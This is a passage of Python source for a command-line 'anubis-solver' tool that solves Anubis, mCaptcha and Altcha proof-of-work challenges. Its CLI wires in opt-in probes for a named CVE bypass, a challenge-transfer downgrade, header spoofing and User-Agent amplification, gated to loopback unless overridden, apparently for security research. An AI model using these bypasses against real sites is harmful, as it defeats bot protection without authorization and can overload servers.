        # A recorded widget payload is {"challenge": {...}, "solution": {...}}.
        obj = payload
        if isinstance(obj.get("challenge"), dict):
            obj = obj["challenge"]

        params = obj.get("parameters")
        if isinstance(params, dict):
            algorithm = str(params.get("algorithm", "SHA-256"))
            cls._check_algorithm(algorithm)
            try:
                nonce = str(params["nonce"])
                salt = str(params["salt"])
                prefix = str(params["keyPrefix"])
            except KeyError as exc:
                raise ChallengeError(
                    f"Altcha challenge is missing {exc.args[0]!r}"
                ) from exc
            expires = params.get("expiresAt")
            key_length = int(params.get("keyLength", 32))
            kdf = ALTCHA_ALGORITHMS[algorithm.strip().lower()][0]
            if kdf == ALTCHA_KDF_PBKDF2 and key_length > ALTCHA_MAX_PBKDF2_KEY:
                raise ChallengeError(
                    f"PBKDF2 keyLength {key_length} exceeds the "
                    f"{ALTCHA_MAX_PBKDF2_KEY}-byte search buffer"
                )
            return cls(
                algorithm=algorithm,
                nonce_hex=nonce,
                salt_hex=salt,
                cost=int(params.get("cost", 1)),
                key_length=key_length,
                key_prefix=prefix,
                signature=obj.get("signature"),
                expires_at=float(expires) if expires is not None else None,
                # Keep the issued parameters byte-for-byte: the server's HMAC
                # covers this object, so a normalised copy would fail it.
                parameters=dict(params),
            )

        if "challenge" in obj and "salt" in obj:
            algorithm = str(obj.get("algorithm", "SHA-256"))
            cls._check_algorithm(algorithm)
            salt_text = str(obj["salt"])
            prefix = str(obj["challenge"])
            nonce_hex = salt_text.encode("utf-8").hex()
            return cls(
                algorithm=algorithm,
                nonce_hex=nonce_hex,
                salt_hex="",
                cost=1,
                key_length=ALTCHA_MAX_KEY,
                key_prefix=prefix,
                counter_mode="string",
                version=1,
                signature=obj.get("signature"),
                salt_text=salt_text,
                parameters={
                    "algorithm": algorithm,
                    "nonce": nonce_hex,
                    "salt": "",
                    "cost": 1,
                    "keyLength": ALTCHA_MAX_KEY,
                    "keyPrefix": prefix,
                },
            )

        raise ChallengeError(f"unrecognised Altcha challenge: {payload!r}")

    def solve(
        self,
        solver: AnubisSolver,
        *,
        threads: int | None = None,
        budget_ms: float | None = None,
    ) -> "AltchaSolution":
        counter, key, elapsed_ms = solver.altcha_solve(
            self.nonce_hex,
            self.salt_hex,
            self.cost,
            self.key_length,
            self.key_prefix,
            self.counter_mode == "string",
            threads=threads,
            budget_ms=budget_ms,
            algorithm=self.digest_bits,
            kdf=self.kdf,
        )
        return AltchaSolution(
            challenge=self,
            counter=counter,
            derived_key=key,
            elapsed_ms=elapsed_ms,
        )


@dataclass
class AltchaSolution:
    """A solved Altcha challenge, ready to submit as the widget payload."""

    challenge: AltchaChallenge
    counter: int
    derived_key: str
    elapsed_ms: float

    def verify(self, solver: AnubisSolver) -> bool:
        """Re-check this proof the way a server would (prefix + derived key)."""
        return solver.altcha_verify(
            self.challenge.nonce_hex,
            self.challenge.salt_hex,
            self.challenge.cost,
            self.challenge.key_length,
            self.challenge.key_prefix,
            int(self.counter),
            self.derived_key,
            self.challenge.counter_mode == "string",
            algorithm=self.challenge.digest_bits,
            kdf=self.challenge.kdf,
        )

    def payload(self) -> dict[str, Any]:
        """The JSON body the widget submits (and the server verifies)."""
        if self.challenge.version == 1:
            body: dict[str, Any] = {
                "algorithm": self.challenge.algorithm,
                "challenge": self.challenge.key_prefix,
                "number": int(self.counter),
                "salt": self.challenge.salt_text or "",
                "took": float(self.elapsed_ms),
            }
            if self.challenge.signature is not None:
                body["signature"] = self.challenge.signature
            return body

        challenge: dict[str, Any] = {
            "parameters": dict(self.challenge.parameters),
        }
        if self.challenge.signature is not None:
            challenge["signature"] = self.challenge.signature
        return {
            "challenge": challenge,
            "solution": {
                "counter": int(self.counter),
                "derivedKey": self.derived_key,
                "time": float(self.elapsed_ms),
            },
        }

    def payload_base64(self) -> str:
        """The payload as the base64 string the widget puts in its hidden field."""
        raw = json.dumps(self.payload(), separators=(",", ":")).encode("utf-8")
        return base64.b64encode(raw).decode("ascii")


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------


def _main(argv: list[str]) -> int:
    import argparse

    parser = argparse.ArgumentParser(
        description=(
            "Solve an anubis proof-of-work challenge and fetch a page, "
            "or solve an mCaptcha config with --mcaptcha"
        )
    )
    parser.add_argument("url", nargs="?", help="URL protected by anubis (or the mCaptcha origin)")
    parser.add_argument("--backends", action="store_true", help="print the backend inventory and exit")
    parser.add_argument(
        "--benchmark", type=float, nargs="?", const=4000.0, metavar="MS",
        help="benchmark every backend per algorithm and print the rates, then exit",
    )
    parser.add_argument(
        "--autotune", type=float, nargs="?", const=4000.0, metavar="MS",
        help="benchmark every algorithm, save the fastest backend, and exit",
    )
    parser.add_argument(
        "--set-backend", action="append", default=[], metavar="ALG=BACKEND",
        help='pin one backend, e.g. --set-backend sha256=opencl (repeatable)',
    )
    parser.add_argument("--threads", type=int, default=None)
    parser.add_argument("--lib", default=None, help="path to libanubis_solver.so")
    parser.add_argument("--timeout", type=float, default=30.0)
    parser.add_argument(
        "--impersonate",
        default=None,
        help='curl_cffi browser profile, e.g. "chrome" or "chrome120"',
    )
    parser.add_argument(
        "--cve",
        action="store_true",
        help="try the CVE-2026-62314 bypass (authorized targets only)",
    )
    parser.add_argument(
        "--allow-remote-cve",
        action="store_true",
        help="allow the CVE bypass against non-loopback targets",
    )
    parser.add_argument(
        "--x-real-ip",
        default="127.0.0.1",
        help="value for the X-Real-IP header (plain IP, or 'none' to omit)",
    )
    parser.add_argument(
        "--transfer-downgrade",
        metavar="SOURCE",
        default=None,
        help=(
            "opt-in: issue a challenge at SOURCE and redeem it against the "
            "URL target (Anubis v1.29.x policy-rule binding downgrade)"
        ),
    )
    parser.add_argument(
        "--target-difficulty",
        type=int,
        default=None,
        help="target rule difficulty for --transfer-downgrade's time wait",
    )
    parser.add_argument(
        "--wait-ms",
        type=float,
        default=None,
        help="explicit wait in milliseconds for --transfer-downgrade",
    )
    parser.add_argument(
        "--allow-remote-downgrade",
        action="store_true",
        help="allow --transfer-downgrade against non-loopback targets",
    )
    parser.add_argument(
        "--subrequest-spoof",
        metavar="DECOY",
        default=None,
        help=(
            "opt-in: subrequest-mode probe; URL is the real protected path, "
            "DECOY is sent as X-Original-Uri (Finding A)"
        ),
    )
    parser.add_argument(
        "--subrequest-query",
        action="store_true",
        help=(
            "opt-in: subrequest-mode probe; URL with query is sent as "
            "X-Forwarded-Uri to the fixed check endpoint (Finding E)"
        ),
    )
    parser.add_argument(
        "--dup-ua",
        metavar="SECOND_UA",
        default=None,
        help=(
            "opt-in: send two literal User-Agent header lines (Finding B)"
        ),
    )
    parser.add_argument(
        "--probe-og",
        nargs="?",
        const="",
        default=None,
        metavar="HOST",
        help="opt-in: fetch URL without solving and report OG metadata (Finding D)",
    )
    parser.add_argument(
        "--probe-x-real-ip",
        metavar="IP",
        default=None,
        help="opt-in: fetch URL with a spoofed X-Real-IP and report the decision (Finding C)",
    )
    parser.add_argument(
        "--probe-metadata-amp",
        action="store_true",
        help=(
            "opt-in: send a 900 KiB User-Agent and report how much is copied "
            "into the challenge metadata (Finding 3-1)"
        ),
    )
    parser.add_argument(
        "--subrequest-fallback",
        action="store_true",
        help=(
            "opt-in: subrequest-mode probe; URL is the protected path and is "
            "sent as both URI headers to the check endpoint (Finding 2-1)"
        ),
    )
    parser.add_argument(
        "--subrequest-missing-uri",
        action="store_true",
        help=(
            "opt-in: request the check endpoint with no original-URI header "
            "(Finding 2-1 documented-Nginx shape)"
        ),
    )
    parser.add_argument(
        "--probe-strip-base-prefix",
        metavar="PREFIX",
        default=None,
        help=(
            "opt-in: test PREFIX../<URL path> against --strip-base-prefix "
            "(Finding 2-2)"
        ),
    )
    parser.add_argument(
        "--allow-remote-probes",
        action="store_true",
        help="allow opt-in probes against non-loopback targets",
    )
    parser.add_argument(
        "--json",
        action="store_true",
        help="print probe/transfer results as JSON",
    )
    parser.add_argument(
        "--no-verify-gpu",
        action="store_true",
        help="skip the CPU re-check of GPU hits (benchmarking only)",
    )
    parser.add_argument(
        "--no-verify-tpu",
        action="store_true",
        help="skip the CPU re-check of TPU hits (benchmarking only)",
    )
    parser.add_argument(
        "--affinity",
        default=None,
        help='CPU affinity: "pcores" (default), "off", or a mask like "0,2,4,6"',
    )
    parser.add_argument(
        "--mcaptcha",
        metavar="SITEKEY",
        default=None,
        help="solve an mCaptcha config for SITEKEY at the given origin and print the token",
    )
    parser.add_argument(
        "--altcha",
        metavar="FILE",
        default=None,
        help='solve an Altcha challenge JSON from FILE ("-" reads stdin) and print the payload',
    )
    args = parser.parse_args(argv)

    if args.affinity is not None:
        os.environ["ANUBIS_CPU_AFFINITY"] = args.affinity

    if args.backends:
        print(AnubisSolver(lib_path=args.lib).backend_report())
        return 0
    if args.benchmark is not None:
        solver = AnubisSolver(lib_path=args.lib)
        print(json.dumps(solver.benchmark_backends(budget_ms=args.benchmark),
                         indent=2, sort_keys=True))
        return 0
    if args.autotune is not None:
        solver = AnubisSolver(lib_path=args.lib)
        print(json.dumps(solver.autotune_backends(budget_ms=args.autotune),
                         indent=2, sort_keys=True))
        return 0
    if args.set_backend:
        solver = AnubisSolver(lib_path=args.lib)
        for spec in args.set_backend:
            if "=" not in spec:
                parser.error(f"--set-backend wants ALG=BACKEND, got {spec!r}")
            algorithm, backend = spec.split("=", 1)
            solver.set_backend(algorithm, backend)
        print(json.dumps(solver.get_backends(), indent=2, sort_keys=True))
        if args.url is None:
            return 0
    if args.url is None and args.altcha is None:
        parser.error(
            "the url argument is required unless --backends/--benchmark/"
            "--autotune/--set-backend/--altcha is used"
        )

    if args.altcha is not None:
        try:
            raw = sys.stdin.read() if args.altcha == "-" else Path(args.altcha).read_text()
            payload = json.loads(raw)
        except (OSError, ValueError) as exc:
            parser.error(f"cannot read the Altcha challenge: {exc}")
        challenge = AltchaChallenge.from_challenge(payload)
        solution = challenge.solve(
            AnubisSolver(lib_path=args.lib, threads=args.threads)
        )
        print(json.dumps(solution.payload(), indent=2, sort_keys=True))
        print(solution.payload_base64())
        return 0

    if args.mcaptcha is not None:
        client = MCaptchaClient(
            args.url,
            lib_path=args.lib,
            threads=args.threads,
            timeout=args.timeout,
            verify_gpu=not args.no_verify_gpu,
        )
        solution = client.solve(args.mcaptcha)
        challenge = solution.challenge
        print(
            f"solved mCaptcha difficulty_factor={challenge.difficulty_factor} "
            f"nonce={solution.nonce} in {solution.elapsed_ms:.1f} ms"
        )
        print(f"{MCAPTCHA_TOKEN_FIELD}={solution.token}")
        return 0

    x_real_ip = None if args.x_real_ip.lower() == "none" else args.x_real_ip
    use_probe_flag = any(
        [
            args.subrequest_spoof is not None,
            args.subrequest_query,
            args.dup_ua is not None,
            args.probe_og is not None,
            args.probe_x_real_ip is not None,
            args.probe_metadata_amp,
            args.subrequest_fallback,
            args.subrequest_missing_uri,
            args.probe_strip_base_prefix is not None,
        ]
    )
    parsed_url = urlsplit(args.url)
    probe_mode = args.transfer_downgrade is not None or use_probe_flag
    client_base = (
        f"{parsed_url.scheme}://{parsed_url.netloc}"
        if probe_mode and parsed_url.scheme and parsed_url.netloc
        else args.url
    )
    client = AnubisClient(
        client_base,
        lib_path=args.lib,
        threads=args.threads,
        timeout=args.timeout,
        use_cve=args.cve,
        allow_remote_cve=args.allow_remote_cve,
        x_real_ip=x_real_ip,
        use_downgrade=args.transfer_downgrade is not None,
        allow_remote_downgrade=args.allow_remote_downgrade,
        use_probes=use_probe_flag,
        allow_remote_probes=args.allow_remote_probes,
        impersonate=args.impersonate,
        verify_gpu=not args.no_verify_gpu,
        verify_tpu=False if args.no_verify_tpu else None,
    )
    if probe_mode:
        parsed = parsed_url
        target_path = (
            (parsed.path or "/") + (("?" + parsed.query) if parsed.query else "")
            if parsed.scheme
            else args.url
        )
        try:
            if args.transfer_downgrade is not None:
                report = client.try_transfer_downgrade(
                    args.transfer_downgrade,
                    target_path,
                    target_difficulty=args.target_difficulty,
                    wait_ms=args.wait_ms,
                )
            elif args.subrequest_spoof is not None:
                report = client.probe_subrequest_spoof(
                    target_path, args.subrequest_spoof
                )
            elif args.subrequest_query:
                report = client.probe_subrequest_query(target_path)
            elif args.dup_ua is not None:
                report = client.probe_duplicate_user_agent(
                    target_path, args.dup_ua
                )
            elif args.probe_og is not None:
                report = client.probe_og_prefetch(
                    target_path,
                    forwarded_host=args.probe_og or None,
                )
            elif args.probe_metadata_amp:
                report = client.probe_metadata_amplification(target_path)
            elif args.subrequest_fallback:
                report = client.probe_subrequest_path_fallback(target_path)
            elif args.subrequest_missing_uri:
                report = client.probe_subrequest_path_fallback(
                    target_path, send_uri_header=False
                )
            elif args.probe_strip_base_prefix is not None:
                report = client.probe_strip_base_prefix(
                    args.probe_strip_base_prefix, target_path
                )
            else:
                report = client.probe_x_real_ip(
                    target_path, args.probe_x_real_ip
                )
        except SolverError as exc:
            print(f"error: {exc}", file=sys.stderr)
            return 2
        if args.json:
            print(json.dumps(report.to_dict(), indent=2, sort_keys=True))
        else:
            for key, value in report.to_dict().items():
                if key == "body":
                    continue
                print(f"{key}: {value}")
            if getattr(report, "body", ""):
                print("body:", report.body[:500])
        if isinstance(report, TransferDowngradeResult):
            return 0 if report.accepted else 1
        return 0
    resp = client.get("/")
    if client.cve_bypasses:
        print("bypassed via CVE-2026-62314 (X-Original-URI); no proof-of-work run")
    for sol in client.solutions:
        print(
            f"solved {sol.algorithm} difficulty={sol.difficulty} "
            f"nonce={sol.nonce} in {sol.elapsed_ms:.1f} ms"
        )
    print(f"HTTP {resp.status_code} ({len(resp.content)} bytes)")
    print(resp.text[:2000])
    return 0 if resp.status_code < 400 else 1


def cli() -> None:
    """Console-script entry point: `anubis-solver ...`."""
    raise SystemExit(_main(sys.argv[1:]))


if __name__ == "__main__":
    raise SystemExit(_main(sys.argv[1:]))
